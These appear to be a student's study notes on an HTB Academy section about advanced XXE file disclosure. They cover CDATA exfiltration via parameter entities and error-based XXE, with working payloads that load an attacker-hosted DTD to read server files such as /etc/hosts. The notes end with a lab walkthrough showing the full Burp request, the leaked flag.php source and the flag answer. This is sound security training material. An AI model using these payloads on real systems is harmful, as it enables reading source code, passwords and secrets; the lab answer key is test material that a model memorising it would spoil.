# Advanced File Disclosure (XXE)

> **Module:** Web Attacks (HTB Academy, CPTS path)
> **Section:** Advanced File Disclosure
> **Status:** Read ✅ | Labs / practice: ⬜

---

## 1. Overview

- Basic XXE (previous section) doesn't always work:
  - Some file formats **break XML** when referenced directly.
  - The app may **not reflect** any input value at all.
- This section covers two techniques for these harder cases:
  1. **CDATA exfiltration** (framework-agnostic, handles any file type/encoding)
  2. **Error-based XXE** (for when nothing is reflected, but errors are shown)

---

## 2. Advanced Exfiltration with CDATA

### 2.1 The Problem
- PHP `php://filter/convert.base64-encode` only works on **PHP**. Need a **universal method** for any backend, including **binary data**.

### 2.2 The Idea — Wrap Output in CDATA
- `<![CDATA[ ... ]]>` tells the XML parser: *treat this as raw data*, ignoring special characters inside.
- If we can wrap the external file's content inside a CDATA block, it won't break XML parsing.

### 2.3 First (Failed) Attempt

```xml
<!DOCTYPE email [
  <!ENTITY begin "<![CDATA[">
  <!ENTITY file SYSTEM "file:///var/www/html/submitDetails.php">
  <!ENTITY end "]]>">
  <!ENTITY joined "&begin;&file;&end;">
]>
```

- **Fails** — XML does **not allow joining internal and external entities** together like this.

### 2.4 The Fix — XML Parameter Entities

- **Parameter entities** start with `%` and are **only usable within the DTD**.
- Key trick: if parameter entities are referenced **from an external source** (our own server), they're all treated as **external**, and **can** be joined:

```xml
<!ENTITY joined "%begin;%file;%end;">
```

### 2.5 Full Working Payload

**Step 1 — Host a DTD file on our machine:**

```bash
echo '<!ENTITY joined "%begin;%file;%end;">' > xxe.dtd
python3 -m http.server 8000
```

**Step 2 — Send this XML to the target:**

```xml
<!DOCTYPE email [
  <!ENTITY % begin "<![CDATA["> <!-- prepend the beginning of the CDATA tag -->
  <!ENTITY % file SYSTEM "file:///var/www/html/submitDetails.php"> <!-- reference external file -->
  <!ENTITY % end "]]>"> <!-- append the end of the CDATA tag -->
  <!ENTITY % xxe SYSTEM "http://OUR_IP:8000/xxe.dtd"> <!-- reference our external DTD -->
  %xxe;
]>
...
<email>&joined;</email> <!-- reference the &joined; entity to print the file content -->
```

- Result: the **raw source code** of `submitDetails.php` is returned — **no base64 decoding needed**, which saves significant time when hunting through many files for secrets/passwords.

### 2.6 Caveats
- Some modern servers block reading certain files (e.g. `index.php`) as a **DoS/self-reference protection** (same protection mentioned for the "billion laughs" style attack earlier).
- This method is especially valuable when:
  - The basic `php://filter` trick doesn't apply (**non-PHP backends**).
  - You need to read **binary** or otherwise XML-unsafe content.

---

## 3. Error-Based XXE

### 3.1 The Problem
- Some apps **reflect nothing** from the XML input at all → no entity we control to display output.
- If the app also shows **no errors** → fully blind (handled in a later section).
- If the app **does show runtime errors** (e.g. unhandled PHP errors) → we can **force an error that leaks the file content**.

### 3.2 Step 1 — Confirm Errors Are Reachable
- Send **malformed XML**: delete a closing tag, mismatch a tag name (e.g. `<roo>` instead of `<root>`), or reference a **non-existent entity**.
- If the app shows a stack trace / error message, it may **leak the web server's directory structure** too — useful on its own for further source review.

### 3.3 Step 2 — Build the Error-Leak DTD

```xml
<!ENTITY % file SYSTEM "file:///etc/hosts">
<!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">
```

- Logic:
  - `%file;` = the content of the target file.
  - `%error;` defines **another entity** that references a **non-existent parameter entity** (`%nonExistingEntity;`) **joined with** `%file;`.
  - Since `%nonExistingEntity;` doesn't exist, the parser **throws an error** — and because `%file;` is concatenated into the same broken reference, **its content gets included in the error message**.
- Other things that can trigger a similar leaking error: a **bad URI**, or **bad characters** in the referenced file.

### 3.4 Step 3 — Trigger It

```xml
<!DOCTYPE email [ 
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %error;
]>
```

- Host the DTD (same `python3 -m http.server 8000` pattern as before) and send this as the XML body (no other XML content needed).
- Result: the **content of `/etc/hosts`** is leaked via the **error message** in the response.

### 3.5 Reading Source Code With This Method
- Just change the file path in the DTD (e.g. `file:///var/www/html/submitDetails.php`).
- **Less reliable than the CDATA method**: subject to **length limitations** and certain **special characters can still break it**.

---

## 4. Decision Guide — Which Technique to Use

| Situation | Technique |
|---|---|
| Input is reflected, file content is XML-safe text | Basic XXE (`file://` directly) — previous section |
| Input is reflected, file has special chars/binary, app is PHP | `php://filter/convert.base64-encode` — previous section |
| Input is reflected, file has special chars/binary, **any backend** | **CDATA + Parameter Entities** (this section) |
| **Nothing is reflected**, but errors ARE shown | **Error-Based XXE** (this section) |
| Nothing is reflected, no errors shown | Fully blind — next section |

---

## 5. Key Takeaways

- **Parameter entities (`%`)** behave differently from regular entities (`&`) — they're DTD-only, but referencing them externally lets you **combine internal + external data**, which normal entities can't do.
- **CDATA wrapping** is the general-purpose way to exfiltrate **any file type** regardless of backend language — more universal than PHP-specific filters.
- **Error messages are a legitimate data exfiltration channel** when direct reflection isn't available — deliberately breaking things (bad entity names, bad URIs) can leak file contents through the error text itself.
- Both advanced techniques typically require **hosting your own external DTD** on a server you control, referenced via `SYSTEM "http://OUR_IP:PORT/xxe.dtd"`.
- Error-based extraction is a **fallback**, not a first choice — it's less reliable (length limits, character issues) than CDATA-based extraction.

---

## 6. Methodology Checklist (reusable)

1. Try basic reflected XXE first (previous section). If it fails on special chars/binary or isn't PHP → move to CDATA method.
2. **CDATA method:**
   - Host a `.dtd` file defining `%begin`, `%file`, `%end`, `%joined` (as parameter entities).
   - Serve it (`python3 -m http.server`).
   - Reference it from target XML via `SYSTEM "http://OUR_IP:PORT/xxe.dtd"`, call `%xxe;`, then print `&joined;` in a reflected field.
3. If **nothing is reflected** at all:
   - Send malformed XML (bad tag, nonexistent entity) → check if errors are shown.
   - If yes → build an error-based DTD joining a bad parameter entity with the target file.
   - Host the DTD, reference it, and let the forced error leak the file content.
4. If no reflection **and** no errors → treat as **fully blind XXE** (next section's technique).

---

## 7. Things to Revisit / Work On

- [ ] Practice hosting a `.dtd` file and referencing it from a vulnerable target (set up local HTTP server workflow)
- [ ] Practice the CDATA + parameter entity payload end-to-end on the HTB exercise
- [ ] Practice triggering and reading error-based leaks on the `/error` exercise variant
- [ ] Get very comfortable with the distinction between `&entity;` (general) vs `%entity;` (parameter, DTD-only)
- [ ] Review why joining external + internal entities directly fails, at a technical/spec level, for better recall
- [ ] Next section: likely fully blind XXE (Out-of-Band / OOB data exfiltration)
- [ ] Skills assessment for XXE

---

## 8. My Notes

<!-- Add your own DTD payloads, hosting setup notes, and lab findings below -->

Question 1
Use either method from this section to read the flag at '/flag.php'. (You may use the CDATA method at '/index.php', or the error-based method at '/error').

> echo '<!ENTITY joined "%begin;%file;%end;">' > xxe.dtd
> python3 -m http.server 8000

### Then i sent the XXE vulnerable request to burpsuite repeater. then i modify the request 

POST /submitDetails.php HTTP/1.1
Host: 10.129.71.209
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: text/plain;charset=UTF-8
Content-Length: 495
Origin: http://10.129.71.209
Connection: keep-alive
Referer: http://10.129.71.209/
Priority: u=0

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY % begin "<![CDATA["> <!-- prepend the beginning of the CDATA tag -->
  <!ENTITY % file SYSTEM "file:///flag.php"> <!-- reference external file -->
  <!ENTITY % end "]]>"> <!-- append the end of the CDATA tag -->
  <!ENTITY % xxe SYSTEM "http://10.10.17.43:8000/xxe.dtd"> <!-- reference our external DTD -->
  %xxe;
]>
<root>
<name>sjrdfh</name>
<tel>whdf</tel>
<email>&joined;</email>
<message>jdkscnjd</message>
</root>

### Request Respond
HTTP/1.1 200 OK
Date: Tue, 24 Nov 2026 23:19:17 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Length: 90
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8

Check your email <?php $flag = "HTB{3rr0r5_c4n_l34k_d474}"; ?>
 for further instructions.

Answer : HTB{3rr0r5_c4n_l34k_d474}
